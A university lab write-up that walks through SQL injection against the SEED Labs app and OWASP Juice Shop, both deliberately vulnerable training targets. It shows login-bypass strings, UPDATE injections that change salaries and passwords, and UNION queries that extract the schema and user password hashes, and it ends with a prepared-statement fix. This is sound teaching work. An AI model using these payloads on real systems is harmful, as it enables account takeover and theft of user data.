# SQL Injection
In this lab we will execute two activities to show how SQL injection vulnerability works and how to exploit it.

Requirements for the activity can be found in the [lab PDF](04_SQLI_LAB.pdf).

## Tools
- Seed Labs project [SQL Injection Attack Lab](https://seedsecuritylabs.org/Labs_20.04/Web/Web_SQL_Injection/)
- OWASP Juice Shop [injection challenges](https://pwning.owasp-juice.shop/companion-guide/latest/part2/injection.html)
- Burp Suite [Community Edition](https://portswigger.net/burp/communitydownload)

# SEED Labs
The tasks for this activities are described in the attached [PDF](SEED%20Labs/Web_SQL_Injection.pdf)
## Setup
To execute the vulnerable web application a machine with Fedora 44 and Docker was used. You can also use the [pre-built SEED VM](https://seedsecuritylabs.org/labsetup.html).

### Hostname mapping
As suggested, we mapped the app's container IP to the hostname `www.seed-server.com`, doing so allows us to access the application from browser at [http://www.seed-server.com](http://www.seed-server.com).
1) Edit `/etc/hosts` file, using a text editor (e.g. `nano`):
```sh
sudo nano /etc/hosts
```
2) Add the following entry at the end of the file:
```/etc/hosts
[...]
10.9.0.5    www.seed-server.com
```
3) Save and restart DNS service:
```sh
sudo systemctl restart systemd-resolved
```

### App setup
In the [`Labsetup.zip`](SEED%20Labs/Labsetup.zip) archive there is a preconfigured compose file that allows us to build the image and starting the required containers. 
1) Extract `Labsetup.zip` in the `Labsetup` folder and enter it
2) Build the image using compose:
```sh
docker compose build
```
3) Start the container:
```sh
docker compose up -d
```

### Useful commands
After building the image the first time, the build step is not required anymore, but it is useful to start/stop the containers. To do so we can use this Docker commands:
```sh
docker compose up -d # Start the containers in detached mode
docker compose down  # Stop the containers
```
If we need to access container's CLI its ID is required:
```sh
docker ps  # Show running containers (with their IDs)
docker exec -it <ID> /bin/bash  # Start and "connect" to container's bash
```

## Tasks
### Task 1
The scope of this task is getting familiar with SQL commands.
We need to start a shell on the database container and then play with `mysql` client program. The database user is `root` and the password is `dees`:
```sh
$ docker ps --format "{{.ID}} {{.Names}}"
65a23ffecc62 mysql-10.9.0.6
e6def19eacef www-10.9.0.5

$ docker exec -it 65 /bin/bash
```
```console
root@65a23ffecc62:/# mysql -u root -pdees
mysql>
```
Then we loaded the `sqllab_users` database and used SQL commands to interact as suggested, e.g. in the screenshot we printed all the information about Alice.
![](attachments/Pasted%20image%2020261103102954.png)
### Task 2.1
In this first injection task we are asked to login from the web login page as the user `admin` without knowing the password. Looking at the implementation we can see the SQL query used during login:
```sql
SELECT id, name, eid, salary, birth, ssn, address, email, nickname, Password
FROM credential
WHERE name=’$input_uname’ and Password=’$hashed_pwd’;
```
As in the `WHERE` statement the password is checked after the username, we can simply try to comment it out, using as username `admin';-- `. The password could be left empty at this point. The SQL command becomes:
```sql
SELECT id, name, eid, salary, birth, ssn, address, email, nickname, Password
FROM credential
WHERE name=’admin’;-- and Password=’$hashed_pwd’;
```
And we successfully logged in as `admin` user.

### Task 2.2
The second task requires to login as `admin` user but using the CLI. The idea is the same as the before, but this time we need to craft directly the correct HTTP GET request. Remembering how the parameters work, and how special characters are handled, the command to use is:
```sh
curl 'www.seed-server.com/unsafe_home.php?username=admin%27--%20'
```
The response will be the HTML code for the `admin` home page.

### Task 2.3
Now we are asked to try running two SQL statements together using the same vulnerability in the login page. 
We know that the semicolon `;` can be used to separate SQL queries. The idea would be to append a statement in the username field, commenting out as before the password check part. Let's try in the username field:
```
"admin'; SELECT email FROM credential WHERE name='alice';-- "
```
We get an error, in particular an SQL syntax error. At this point we tried other queries with the same idea of appending a statement after the first semicolon, but without succeeding. 

Searching through the manual and internet, we found out from [better-php.net](https://better-php.net/manual/en/mysqli.quickstart.multiple-statement) that
> "The API functions [mysqli::query()](https://better-php.net/manual/en/mysqli.query) and [mysqli::real_query()](https://better-php.net/manual/en/mysqli.real-query) do not set a connection flag necessary for activating multi queries in the server. An extra API call is used for multiple statements to reduce the damage of accidental SQL injection attacks. An attacker may try to add statements such as `; DROP DATABASE mysql` or `; SELECT SLEEP(999)`. If the attacker succeeds in adding SQL to the statement string but [mysqli::multi_query()](https://better-php.net/manual/en/mysqli.multi-query) is not used, the server will not execute the injected and malicious SQL statement."

In this case the implementation uses the `query()` command, so we can't append statements in a single query. 

### Task 3.1
In the next tasks we are required to modify database contents, exploiting the `UPDATE` statement used in the page dedicated to profile editing. The query implemented this time is:
```sql
UPDATE credential 
SET	nickname=’$input_nickname’,
	email=’$input_email’,
	address=’$input_address’,
	Password=’$hashed_pwd’,
	PhoneNumber=’$input_phonenumber’
WHERE ID=$id;
```

The idea is the same as per the login exploit, in fact we can craft the query we want using again comments and SQL syntax. 

The first objective is to modify our own salary, assuming we are Alice. After login (using as username `alice'-- `) we can move on the edit profile page, and do some tests.
Starting from the `NickName` field, we tried:
1) Adding salary to the query by keeping the correct ID field:
```
"ali', salary=35000 WHERE ID=$id;-- "
```
 This produced no result or errors, so maybe the `WHERE` statement produced no results.
 2) Adding only the salary:
```
"ali', salary=35000;-- "
```
This in fact worked, but had the collateral effect of modifying all the columns in the database (you can check through CLI or `Admin` home page).
3) We need to restrict the `UPDATE`, so we tried with a numerical ID:
```
"ali', salary=30000 WHERE ID=1-- "
```
This produced the correct result, but only because Alice has ID=1. In the next task we will see how to avoid the need of knowing the ID.

> What was the problem in the first attempt? Actually the variable `$id` in the original statement is substituted by PHP before executing the query, so putting it as text in the form field has the effect of it being interpreted as simple text, and not an actual variable.
 
 In the following screenshots you can see the profile before and after the update.![](attachments/Pasted%20image%2020261103114832.png)
![](attachments/Pasted%20image%2020261103120319.png)

### Task 3.2
To modify the salary of other people we can reuse the previous result at point 3. The only problem is that we need to know the corresponding ID, but we can change the `WHERE` condition to avoid that. Using for example the name we can insert in the `NickName` field:
```
"', salary=1 WHERE name='Boby'-- "
```
And now Boby has a salary of 1 dollar only (you can check through `Admin` home page).

### Task 3.3
In this task we want to change the password of user Boby. In fact using the `WHERE` trick we can change the password of every user. The main problem here is the fact that the password is hashed.
Our first though is to proceed as before but working in the `Password` field. As first attempt we try
```
"pwd' WHERE name='Boby'-- "
```
but this doesn't work. Looking at the implementation, the password field is taken as `$input_pwd` variable and used as input for the hash function that is then inserted in the query. So what we've done is changing Alice's password to the string "`pwd' WHERE name='Boby'-- `", the query was not altered as we wanted.

Is there a way we can both send the new password and modify the query? Yes, we can observe that in the query after the password they set the phone number, and this is directly inserted from input. So we can forge a request in the following manner:
1) Set the password you want in the `Password` field
2) Set the phone number with the following string:
```
"' WHERE name='Boby'-- "
```
The final query becomes:
```sql
UPDATE credential 
SET	nickname=’$input_nickname’,
	email=’$input_email’,
	address=’$input_address’,
	Password=’$hashed_pwd’,
	PhoneNumber=’’ 
WHERE name=’Boby’-- WHERE ID=$id;
```
And `$hashed_pwd` is the correct hash of the inserted password.
Now try logging in as Boby with the new password: it works!

### Task 4
The last task asks to fix the SQL injection vulnerability in the file `unsafe.php` using prepared statements.
To test it we can go to the page [`www.seed-server.com/defense/`](http://www.seed-server.com/defense/), where if we insert the correct username and password we can see the employee's information.
This page is vulnerable as if you login as done in the first task (e.g. using as username `alice'-- ` and an empty password) you can get the user's data.

The vulnerable part of the code is the following:
```php
$result = $conn->query("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name= '$input_uname' and Password= '$hashed_pwd'");
```
To fix it we can use prepared statements in the following way:
```php
$stmt = $conn->prepare("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name= ? and Password= ?");
$stmt->bind_param("ss", $input_uname, $hashed_pwd);
$stmt->execute();
$result = $stmt->get_result();
```
To apply the modification we must rebuild the image and restart the containers.
Now the website doesn't work anymore when we insert `name'-- ` in the username, because the fields are treated as plain text in the query. 

# OWASP Juice Shop
In this activity we will execute two challenges in OWASP Juice Shop application. The first one is about [extracting the DB schema definition](https://pwning.owasp-juice.shop/companion-guide/latest/part2/injection.html#_exfiltrate_the_entire_db_schema_definition_via_sql_injection) and the second one is about [retrieving all user credentials](https://pwning.owasp-juice.shop/companion-guide/latest/part2/injection.html#_retrieve_a_list_of_all_user_credentials_via_sql_injection).

## Setup
To run the application locally [through Docker](https://pwning.owasp-juice.shop/companion-guide/latest/part1/running.html#_docker_image), you can use the following command:
```sh
docker run -d -p 127.0.0.1:3000:3000 bkimminich/juice-shop
```
The image is automatically pulled and the container is started, you can reach the app at [http://localhost:3000/](http://localhost:3000/).

To simplify the analysis we used Burp Suite and its integrated proxied browser to analyze and forge network traffic.

## DB schema definition exfiltration
The first idea we explored was the [`Request data export`](http://localhost:3000/#/privacy-security/data-export) feature. On that page you can select the export format and you must complete a captcha challenge to proceed. A new page with the user data opens, nothing more. After playing for a bit, we couldn't find an SQL injection path. Plus, the captcha image is a little buggy, so sometimes it doesn't appear and you can't proceed. 

While returning to the home page, the proxy showed a `GET` request to `/rest/products/search?q=`, so there is a parameter, but it is empty. We tried searching something through the search bar:
1) The URL in browser changed (e.g. http://localhost:3000/#/search?q=apple)
2) No request appeared in the proxy history

Strange behavior, but could be that the search process is done locally. Maybe the first request through the REST API downloaded the whole list of products. Let's explore it.

Using BURP Repeater feature, we forged the request to `/rest/products/search?q=apple`, and the response showed actually the JSON of the related products, as shown in the following screenshot.
![](attachments/Pasted%20image%2020261108154932.png)

We can at this point try to produce an error, usually the logs are helpful as we learned from previous challenges. Changing `apple` with `'--`, produced a 500 code followed by the error:
```json
"error": {
    "message": "SQLITE_ERROR: incomplete input",
    "stack": "Error: SQLITE_ERROR: incomplete input",
    "errno": 1,
    "code": "SQLITE_ERROR",
    "sql": "SELECT * FROM Products WHERE ((name LIKE '%'--%' OR description LIKE '%'--%') AND deletedAt IS NULL) ORDER BY name"
}
```

From this error we learn two things: we are using SQLite and we got the SQL statement the app is using. Taking a look at SQLite website we found out that it uses a [schema table](https://www.sqlite.org/schematab.html) to store the schema for a database. It would be nice and helpful for further data exfiltration to obtain it. As it is a table stored in the database itself, we could try to do a union-based attack.

First of all we need to find the number of columns resulting from the query. To achieve this we forged the request 
```http
GET /rest/products/search?q='))%20ORDER%20BY%201;-- HTTP/1.1
```
and then we used intruder to test all the values from 1 to 20. As shown in the screenshot, from the value 11 we get an error, so, the number of columns is exactly 10.
![](attachments/Pasted%20image%2020261109113908.png)

Now we can try to experiment with `UNION`.This is what we tried:
1) Exfiltrating `sql` column from the schema table (called `sqlite_schema`)
```http
GET /rest/products/search?q='))%20UNION%20SELECT%20sql,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL%20FROM%20sqlite_schema-- HTTP/1.1
```
This produces an error (i.e. "`Unexpected path [...]`") but marks the challenge as completed. We must change something.
2) Exfiltrating the whole schema table (remembering it has only 5 columns)
```http
GET /rest/products/search?q='))%20UNION%20SELECT%20*,NULL,NULL,NULL,NULL,NULL%20FROM%20sqlite_schema%20-- HTTP/1.1
```
This returns all the products plus the DB schema structure as last elements. We must remove the unwanted products.
3) Filtering to get only the schema table
```http
GET /rest/products/search?q=nothing'))%20UNION%20SELECT%20*,NULL,NULL,NULL,NULL,NULL%20FROM%20sqlite_schema%20-- HTTP/1.1
```
This produces finally the wanted result.

Basically the query became
```sql
 SELECT * FROM Products WHERE ((name LIKE 'nothing')) UNION SELECT *,NULL,NULL,NULL,NULL,NULL FROM sqlite_schema
```
and the response contains a JSON with for example this structure
```json
...
{
	"id":"table",
	"name":"Addresses",
	"description":"Addresses",
	"price":5,
	"deluxePrice":"CREATE TABLE `Addresses` (`UserId` INTEGER REFERENCES `Users` (`id`) ON DELETE NO ACTION ON UPDATE CASCADE, `id` INTEGER PRIMARY KEY AUTOINCREMENT, `fullName` VARCHAR(255), `mobileNum` INTEGER, `zipCode` VARCHAR(255), `streetAddress` VARCHAR(255), `city` VARCHAR(255), `state` VARCHAR(255), `country` VARCHAR(255), `createdAt` DATETIME NOT NULL, `updatedAt` DATETIME NOT NULL)",
	"image":null,
	"alternateImages":null,
	"createdAt":null,
	"updatedAt":null,
	"deletedAt":null
},
...
```

Now the last thing to do is interpreting this result, to avoid becoming mad we can do this with the help of a LLM (e.g. Gemini). The reconstructed DB contains the following:

| Table                                          | Details                                                            |
| ---------------------------------------------- | ------------------------------------------------------------------ |
| **Users**                                      | User management (ID, username, email, password, role, token, etc.) |
| **Products**                                   | Products catalogue (ID, name, description, price, images, etc.)    |
| **Baskets / BasketItems**                      | Basket management (items, quantities, etc.)                        |
| **Addresses / Cards / Wallets**                | Personal user data (addresses, credit cards, etc.)                 |
| **SecurityQuestions / SecurityAnswers**        | Q&A to recover accounts                                            |
| **Challenges / ChallengeDependencies / Hints** | Juice Shop challenges tracking                                     |
| **Complaints / Feedbacks / Memories**          | Relative functionality management                                  |
| **Captchas / ImageCaptchas**                   | CAPTCHA management                                                 |
| **Deliveries / Quantities / Recycles**         | Shipping, warehouse management                                     |
| **PrivacyRequests**                            | Data deletion requests management                                  |
Now let's try exfiltrating something useful for a potential attacker.

## Retrieve user credentials
From the previous activity we know that there is a table `Users` that contains user details. It has the following structure:
```sql
CREATE TABLE `Users` (
  `id` INTEGER PRIMARY KEY AUTOINCREMENT, 
  `username` VARCHAR(255) DEFAULT '', 
  `email` VARCHAR(255) UNIQUE, 
  `password` VARCHAR(255), 
  `role` VARCHAR(255) DEFAULT 'customer', 
  `deluxeToken` VARCHAR(255) DEFAULT '', 
  `lastLoginIp` VARCHAR(255) DEFAULT '0.0.0.0', 
  `profileImage` VARCHAR(255) DEFAULT '/assets/public/images/uploads/default.svg', 
  `totpSecret` VARCHAR(255) DEFAULT '', 
  `isActive` TINYINT(1) DEFAULT 1, 
  `createdAt` DATETIME NOT NULL, 
  `updatedAt` DATETIME NOT NULL, 
  `deletedAt` DATETIME
)
```

As suggested, we can try to craft a union based attack to extract data from this table. At this point we know how to proceed from the previous challenge, so we crafted the following query in Burp Repeater to extract only most useful information:
```http
GET /rest/products/search?q=nothing'))%20UNION%20SELECT%20id,username,email,password,NULL,NULL,NULL,NULL,NULL,NULL%20FROM%20Users%20-- HTTP/1.1
```
This worked at first try, as for example we get:
```json
...
{
	"id":3,
	"name":"bender",
	"description":"bender@juice-sh.op",
	"price":"0c36e517e3fa95aabf1bbffc6744a4ef",
	"deluxePrice":null,
	"image":null,
	"alternateImages":null,
	"createdAt":null,
	"updatedAt":null,
	"deletedAt":null
},
...
```
So, even if the wrong field names, we have in our hands the user ID, username, email and hashed password. This completes the challenge. 

At this point a real attacker would try to search for weak passwords computing hashes from dictionaries or directly comparing pre-computed hashes, as there is no salt in this case.

> Why we skipped probing the data types in columns? We found out that SQLite implements [Flexible Typing](https://www.sqlite.org/flextypegood.html), so the content can be stored "in any desired format, regardless of the declared datatype of the column". This allows UNION to work with different data types in the columns, simplifying the attack.

---
[Emanuele Pines](https://mnlpns.it) - Cybersecurity Lab Course - A.Y. 2026/2027 - University Of Trieste